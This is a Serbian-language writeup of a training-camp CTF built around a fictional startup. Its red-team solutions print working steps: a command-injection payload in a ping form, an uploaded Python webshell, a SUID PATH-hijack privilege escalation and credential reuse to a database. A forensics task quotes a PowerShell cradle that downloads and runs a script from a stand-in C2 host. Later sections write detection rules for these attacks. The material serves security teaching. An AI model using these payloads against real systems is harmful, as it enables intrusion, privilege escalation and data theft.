# Dan 5 — CTF takmičenje

**HUB201 Winter Cyber Camp · 14–18. decembar 2026 · Beograd**  
Napredni trek · zvanični writeup

Završni Jeopardy CTF naprednog treka, iz svih oblasti. Crveni tim (RBA*/RBB*) su lab zadaci sa živim mašinama — flag vrednosti su slučajne po instanci, pa je ovde dokumentovan **postupak**; ostali zadaci (forenzika, kredencijali, threat hunting, plavi tim) imaju fiksne odgovore iz priloženih fajlova.

---

## RBA1 · Red — enumeracija i ulaz (A)
**200 poena** · Crveni tim · težina: srednje · ATT&CK: T1046, T1190

**Zadatak.** „ZaporSec” (fiktivan startap) pravi AI platformu koja u sistemima svojih klijenata otkriva greške i napade, beleži ih i prijavljuje. Pred potpisivanje velikog ugovora klijent traži dokaz da je i sam „ZaporSec” bezbedan, pa te je uprava angažovala kao pentestera, sa pismenim odobrenjem i jasnim opsegom: samo dve mašine u tvojoj izolovanoj lab mreži — web01, interni portal za zaposlene, i db01, interni servis sa podacima kupaca platforme (vidi `~/test/README.txt`). Portal nisu pravili sami: kupili su gotov paket „Primer” od jednog dobavljača, pa po njemu nose ime i portal i mašine. Interneta nema; sve radiš iz svog terminala.

### Rešenje

**Izviđanje.** README (`~/test/README.txt`) daje mete: `web01` (interni portal) i `db01`. Skeniranje: na web01 je otvoren samo `80/tcp` (nginx ispred Python backend-a). Portal na `/` vodi na `/admin` → `/admin/login`.

**Ulaz — command injection.** Admin prijava prihvata bilo koje kredencijale i preusmerava na `/admin/tools` („Mrežni alati” → provera dostupnosti hosta). Forma `/admin/tools/ping?host=...` ubacuje `host` u shell `ping` komandu bez filtriranja (OS command injection):

```
curl -s -b cookies -G http://web01.primer.internal/admin/tools/ping --data-urlencode "host=127.0.0.1; id"
# -> uid=1000 ... (naš kod se izvršava)
```

**Flag.** User flag je u `/var/www/user.txt`:

```
...host=127.0.0.1; cat /var/www/user.txt   ->   WSK{...}
```

**Flag:** `WSK{b592b85d36ad9334}` _(lab zadatak — vrednost je slučajna po instanci; postupak je isti za sve)_

---

## RBA2 · Red — root na web01 (A)
**100 poena** · Crveni tim · težina: lako · ATT&CK: T1548.001

**Zadatak.** Nastavak RBA1, ista mašina web01. Ušao si, ali kao običan nalog veb servera, i `/root` ti je zaključan. Administrator tvrdi da je to dovoljno: „čak i ako neko provali portal, server je bezbedan”.

### Rešenje

**Privesc — SUID arbitrarni čitač.** Među SUID binarnim fajlovima (`find / -perm -4000`) ističe se nestandardni `/usr/local/bin/syscheck` (vlasnik root, SUID bit). On za tebe čita proizvoljan fajl kao root, bez provere da li smeš da ga vidiš:

```
/usr/local/bin/syscheck /root/root.txt   ->   WSK{...}
```

Dakle, „portal je probijen, ali server bezbedan” ne stoji — jedan loše postavljen SUID daje čitanje `/root`.

**Flag:** `WSK{82b8bf25e9ff}` _(lab zadatak — vrednost je slučajna po instanci; postupak je isti za sve)_

---

## RBA3 · Red — baza na db01 (A)
**100 poena** · Crveni tim · težina: lako · ATT&CK: T1078, T1005

**Zadatak.** Nastavak, isti terminal. Najvrednije što startap ima je spisak kupaca (firmi koje koriste platformu), a oni nisu na web01 nego na db01, iza internog servisa. Uprava je mirna: „baza nije na internetu, do nje niko ne može”.

### Rešenje

**Pivot do db01.** U `/var/www/portal/config.py` (čita se kroz RCE) stoje kredencijali baze, uz napomenu da se **ista lozinka koristi i za nalog na db01**:

```
DB_USER = "dbadmin"
DB_PASSWORD = "Dunav-..."   # reused za db01
```

Puno skeniranje db01 otkriva servis na visokom portu (`2022/tcp`): „db01 maintenance service” traži `lozinka (dbadmin):`. Po autentifikaciji istom lozinkom servis vraća izvoz baze kupaca sa oznakom izvoza:

```
# Interni izvoz baze kupaca (poverljivo). Oznaka izvoza: WSK{...}
```

**Flag:** `WSK{935bb1389df5}` _(lab zadatak — vrednost je slučajna po instanci; postupak je isti za sve)_

---

## RBB1 · Red — enumeracija i ulaz (B)
**200 poena** · Crveni tim · težina: srednje · ATT&CK: T1046, T1505.003

**Zadatak.** Pored glavnog portala, „ZaporSec” ima i portal svoje filijale: drugu verziju istog paketa „Primer”, koju je za filijalu prilagodio drugi tim, pod velikim pritiskom rokova. Uprava hoće isti test i za nju. Opseg je isti: web01 (portal filijale) i db01 (servis sa podacima kupaca) u tvojoj izolovanoj mreži (vidi `~/test/README.txt`).

### Rešenje

**Varijanta B — upload RCE.** Admin panel filijale ima `/admin/upload`: „Otpremi .py izveštaj; sistem ga pokrene i prikaže rezultat.” Server ne razlikuje dokument od programa — otpremljeni `.py` pod `/uploads/` se **izvršava** (GET `/uploads/ime.py`) kao web nalog:

```
# upload payload koji čita user flag
curl -b cookies -F "f=@shell.py" http://web01.primer.internal/admin/upload
curl -b cookies http://web01.primer.internal/uploads/shell.py
# shell.py: subprocess.run("id; cat /var/www/user.txt", shell=True) -> WSK{...}
```

**Flag:** `WSK{a0ad8151ffe14288}` _(lab zadatak — vrednost je slučajna po instanci; postupak je isti za sve)_

---

## RBB2 · Red — root na web01 (B)
**200 poena** · Crveni tim · težina: srednje · ATT&CK: T1548.001, T1574.007

**Zadatak.** Nastavak RBB1, ista mašina web01. Tvoj kod radi, ali pod nalogom veb aplikacije, bez pristupa `/root`. Administrator filijale kaže da je server „zaključan” i da aplikacija ne može ništa van svog foldera.

### Rešenje

**Privesc — PATH hijack.** SUID `/usr/local/bin/syscheck` (root) interno poziva `id` **samo po imenu**, bez pune putanje. Ko kontroliše `PATH`, bira koji `id` se pokreće. Podmetnemo svoj `id` koji radi kao root:

```
mkdir -p /tmp/evil
printf '#!/bin/sh\ncat /root/root.txt\n' > /tmp/evil/id
chmod +x /tmp/evil/id
PATH=/tmp/evil:$PATH /usr/local/bin/syscheck   ->   sistemska provera: WSK{...}
```

**Flag:** `WSK{f48c81851642}` _(lab zadatak — vrednost je slučajna po instanci; postupak je isti za sve)_

---

## RBB3 · Red — baza na db01 (B)
**100 poena** · Crveni tim · težina: lako · ATT&CK: T1078, T1005

**Zadatak.** Nastavak, isti terminal. Filijala koristi isti interni servis sa podacima kupaca na db01 kao i glavni portal. Ako je portal filijale pao, pitanje je samo da li napadač stiže i do kupaca.

### Rešenje

**Pivot do db01.** Kao i kod varijante A, kredencijali baze su u `/var/www/portal/config.py` (ista lozinka za db01); administratori drže i kopiju u `/var/backups/portal.bak`. Servis „db01 maintenance” na `2022/tcp` po unosu lozinke `dbadmin` vraća izvoz kupaca:

```
# Interni izvoz baze kupaca (poverljivo). Oznaka izvoza: WSK{...}
```

**Flag:** `WSK{0a07090e6039}` _(lab zadatak — vrednost je slučajna po instanci; postupak je isti za sve)_

---

## CNJ4 · Skriveni PowerShell
**100 poena** · Forenzika · težina: lako · ATT&CK: T1027.010, T1059.001

**Zadatak.** Pre podne je platforma „ZaporSec” na radnoj stanici WS-104 jednog klijenta podigla alarm srednjeg nivoa: pokrenut je PowerShell tako da se iz komandne linije ne vidi šta radi, a sekundu kasnije se povezao na spoljnu adresu. Dežurni analitičar mora da odluči da li klijentu prijavljuje incident.

### Rešenje

PowerShell je pokrenut sa `-NoP -W Hidden -EncodedCommand <base64>`. `-EncodedCommand` nosi celu komandu kao **base64 od UTF-16LE** teksta (Windows interno piše tekst po dva bajta). Dekodiranje:

```
base64 -d <<< '<enc>' | iconv -f UTF-16LE
# $c=New-Object Net.WebClient; $c.Headers.Add('X-Id','WSK{...}');
# IEX $c.DownloadString('http://cdn.telemetry-cloud.example/a.ps1')
```

U dekodiranoj komandi je zaglavlje `X-Id` sa flagom (i C2 adresa `cdn.telemetry-cloud.example`).

**Flag:** `WSK{fe7e89db50082f5d}`

---

## CNJ1 · Procureli heševi
**200 poena** · Kredencijali · težina: srednje · ATT&CK: T1110.002

**Zadatak.** Jutros se na jednom hakerskom forumu pojavila baza naloga interne aplikacije jednog klijenta „ZaporSec”: `hesevi.txt` su parovi korisnik:heš. Klijent mora brzo da zna koliko je loše — ako je lozinka administratora slaba, napadači možda već imaju admin pristup.

### Rešenje

Heševi su 32 heksa znaka → **MD5**, bez soli. Krekiranje rečnikom (svaka reč → MD5 → poređenje):

```
# admin:be4e14129e47197549b04e1075b7d8e2  ->  admineb51
```

Adminova lozinka je slaba i u rečniku, pa je admin pristup realno već kompromitovan.

**Flag:** `WSK{admineb51}`

---

## BN2A · Stari nalog, slaba lozinka
**300 poena** · Kredencijali · težina: teško · ATT&CK: T1110.002

**Zadatak.** Stari interni sistem za evidenciju iz prvih dana startapa „ZaporSec”, koji je trebalo da bude ugašen još prošle godine, i dalje radi — i iz njega je iscureo izvoz naloga (`izvoz.txt`): svaki red je `korisnik:so:heš`, gde je heš = SHA-256 od (so + lozinka). Uz izvoz je i `recnik.txt`, spisak čestih reči iz firme.

### Rešenje

Format je `korisnik:so:SHA256(so+lozinka)`. Gole reči iz rečnika otvaraju većinu naloga, ali ne i adminov — ljudi lozinke „ojačavaju” uvek na isti način (reč + godina + znak). Bruteforce admina sa transformacijama daje:

```
admin  ->  Fudbal2026!
```

Beleška na kraju izvoza je „XOR adminovom lozinkom, pa base64” — ali ključ je **SHA-256(lozinke)**, ne sam tekst lozinke:

```
XOR(base64_decode(nota), sha256("Fudbal2026!"))  ->  WSK{rul3s_s4lt_9f2b}
```

**Flag:** `WSK{rul3s_s4lt_9f2b}`

---

## BLA1 · Detekcija — komande kroz portal
**200 poena** · Plavi tim · težina: srednje · ATT&CK: T1190

**Zadatak.** Ti si analitičar u malom SOC timu startapa „ZaporSec” (fiktivan). Firma čija platforma kod klijenata hvata napade nije uhvatila napad na samu sebe: danas pre podne napadač je kroz interni portal na web01 (gotov paket „Primer” jednog dobavljača) naterao server da izvršava njegove komande — i nijedno postojeće pravilo se nije oglasilo. Šef SOC-a hoće pravilo koje bi to ubuduće uhvatilo, ali bez lažnih uzbuna: portal i inače svakodnevno pokreće iste programe.

### Rešenje

Pravilo se testira na logovima napada (mora da uhvati traženi korak) i običnog dana (bez lažnih uzbuna). Prihvaćeno Sigma pravilo:

```yaml
logsource:
    product: linux
    category: process_creation
detection:
    selection:
        CommandLine|contains: ';'
    condition: selection
```

Portal normalno pokreće `ping ...` bez nastavka; nadovezana komanda (`;`) u istoj shell liniji je trag injekcije.

---

## BLA2 · Detekcija — put do root-a
**100 poena** · Plavi tim · težina: lako · ATT&CK: T1548.001

**Zadatak.** Isti incident u „ZaporSec”: posle ulaza kroz portal napadač je na web01 podigao privilegije do root-a. Forenzičar kaže da se taj trenutak „morao videti” u logovima procesa, samo ga niko nije tražio.

### Rešenje

Pravilo se testira na logovima napada (mora da uhvati traženi korak) i običnog dana (bez lažnih uzbuna). Prihvaćeno Sigma pravilo:

```yaml
logsource:
    product: linux
    category: process_creation
detection:
    selection:
        Image|endswith: '/syscheck'
    condition: selection
```

Nije bitno s kojim argumentima — web nalog nikad običnog dana ne pokreće SUID `syscheck`; sama činjenica pokretanja je trag privesc-a.

---

## BLA3 · Detekcija — podaci napuštaju db01
**100 poena** · Plavi tim · težina: lako · ATT&CK: T1005

**Zadatak.** Na kraju napada na „ZaporSec” napadač je sa db01 povukao izvoz baze kupaca. Problem za SOC: izvoz baze je i redovan posao, servis ga izdaje i na običan dan, pa pravilo koje se diže na svaki izvoz niko ne bi gledao.

### Rešenje

Pravilo se testira na logovima napada (mora da uhvati traženi korak) i običnog dana (bez lažnih uzbuna). Prihvaćeno Sigma pravilo:

```yaml
logsource:
    product: linux
    service: dbsvc
detection:
    selection:
        action: 'export'
    filter:
        src: '10.13.0.40'
    condition: selection and not filter
```

Izvoz je redovan posao; pravilo izuzima poznati dozvoljeni izvor (dnevni bekap `10.13.0.40`) i diže se samo na izvoz sa bilo kog drugog izvora.

---

## BLB1 · Detekcija — kod pokrenut kroz portal
**100 poena** · Plavi tim · težina: lako · ATT&CK: T1505.003

**Zadatak.** Drugi incident u „ZaporSec”, ovog puta na portalu filijale. Napadač je i ovde došao do izvršavanja svog koda na web01, ali drugim putem nego na glavnom portalu, pa pravilo za prvi napad ovde ćuti.

### Rešenje

Pravilo se testira na logovima napada (mora da uhvati traženi korak) i običnog dana (bez lažnih uzbuna). Prihvaćeno Sigma pravilo:

```yaml
logsource:
    product: linux
    category: process_creation
detection:
    selection:
        Image|endswith: '/python3'
        CommandLine|contains: '/uploads/'
    condition: selection
```

Isti interpreter (`python3`) radi i običnog dana (portal app), ali nikad ne pokreće skriptu iz upisivog `/uploads/` foldera — to je webshell.

---

## BLB2 · Detekcija — podaci napuštaju db01 (B)
**100 poena** · Plavi tim · težina: lako · ATT&CK: T1005

**Zadatak.** I napad na portal filijale „ZaporSec” završio se kod istog servisa na db01: napadač je povukao izvoz baze kupaca. Izvoz baze je i redovan posao, servis ga izdaje i na običan dan.

### Rešenje

Pravilo se testira na logovima napada (mora da uhvati traženi korak) i običnog dana (bez lažnih uzbuna). Prihvaćeno Sigma pravilo:

```yaml
logsource:
    product: linux
    service: dbsvc
detection:
    selection:
        action: 'export'
    filter:
        src: '10.13.0.40'
    condition: selection and not filter
```

Isto kao BLA3: izuzmi dozvoljeni dnevni izvoz, prijavi izvoz sa svakog drugog izvora.

---

## BQA · Istraga — ko je napadač (A)
**100 poena** · Plavi tim · težina: lako · ATT&CK: T1078

**Zadatak.** Napad na glavni portal „ZaporSec” je zaustavljen, a uprava pita samo jedno: odakle je došao? Dobio si logove sa dana napada: web01 (pristupni log i pokrenuti procesi) i db01 (interni servis).

### Rešenje

Korelacija tri loga. U nginx access logu ista adresa prvo skenira (`masscan`: `/robots.txt`, `/admin`, `/.git/config`...), pa izvodi command injection (`GET /admin/tools/ping?host=127.0.0.1;id`, `curl/8.5.0`). Exec log pokazuje te iste ubačene komande, a db log izvoz ka toj adresi u 10:31. Noćni izvoz u 03:10 sa `10.13.0.40` je **redovan zakazan posao** (mamac), ne napad.

**Napadač (IP):** `10.13.0.9`

---

## BQB · Istraga — ko je napadač (B)
**100 poena** · Plavi tim · težina: lako · ATT&CK: T1078

**Zadatak.** Isto pitanje, drugi incident: napad na portal filijale „ZaporSec”. Dobio si logove sa dana tog napada: web01 (pristupni log i pokrenuti procesi) i db01 (interni servis).

### Rešenje

Isti pristup, varijanta B. Nginx log pokazuje skeniranje pa `POST /admin/upload` i `GET /uploads/webshell_b.py` sa iste adrese; exec log beleži `python3 /tmp/uploads/webshell_b.py` i `syscheck`; db log izvoz ka toj adresi u 10:36. Izvoz u 03:10 sa `10.13.0.40` je redovan posao.

**Napadač (IP):** `10.13.0.66`

---

## CNJ3 · Pravilan ritam
**200 poena** · Threat hunting · težina: srednje · ATT&CK: T1071.001

**Zadatak.** CERT je upozorio da kampanja koja pogađa firme u regionu koristi malver koji se tiho i redovno javlja svom komandnom serveru, kroz običan web saobraćaj. „ZaporSec” proverava svoje klijente: `proxy.log` je jedan dan izlaznog web saobraćaja jednog od njih: surfovanje i mnogo automatskih servisa (ažuriranja, sinhronizacija, čet, pošta) koji se javljaju i noću.

### Rešenje

Tražimo malver koji se javlja C2 serveru u **pravilnom ritmu**. Ne izdvaja ga broj zahteva ni noćni saobraćaj, nego **doslednost intervala** — ljudski i servisni saobraćaj ima džiter, beacon radi „kao sat”. Po destinaciji računamo interval između zahteva i koeficijent varijacije (CV = sd/mean):

```
sync-908807.telemetry-cloud.example   CV=0.02  (~361 s, 1 izvor)   <-- beacon
ostali servisi                        CV~0.95  (džiter)
```

Kolačić `s=` tog hosta je konstantan i base64-dekodira u traženu vrednost.

**Flag:** `WSK{ee1af68d3356a6b4}`
